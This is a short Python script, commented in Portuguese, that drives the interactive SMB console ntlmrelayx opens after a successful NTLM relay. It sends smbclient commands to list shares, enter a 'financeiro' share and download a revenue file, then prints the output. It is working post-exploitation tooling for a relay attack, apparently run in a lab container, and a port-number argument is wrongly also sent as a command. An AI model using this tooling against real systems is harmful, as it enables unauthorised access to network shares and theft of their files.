#!/usr/bin/env python3
"""Cliente do console TCP (127.0.0.1:11000) que o ntlmrelayx -i abre apos
relay SMB bem-sucedido. Manda comandos do smbclient e imprime a resposta.

Uso (dentro do container relay):
    python3 /tmp/relay_shell_client.py "shares" "use financeiro" "ls" "get receita_2026.txt"
"""
import socket
import sys
import time

PORT = int(sys.argv[1]) if sys.argv[1].isdigit() else 11000
cmds = sys.argv[1:]

s = socket.create_connection(("127.0.0.1", PORT), timeout=5)
s.settimeout(1.2)


def drain() -> str:
    out = b""
    try:
        while True:
            d = s.recv(65535)
            if not d:
                break
            out += d
    except socket.timeout:
        pass
    return out.decode("latin-1", "replace")


print(drain(), end="")
for c in cmds:
    s.sendall((c + "\n").encode())
    time.sleep(0.7)
    print(drain(), end="")
print("\n--- fim do console ---")
s.close()
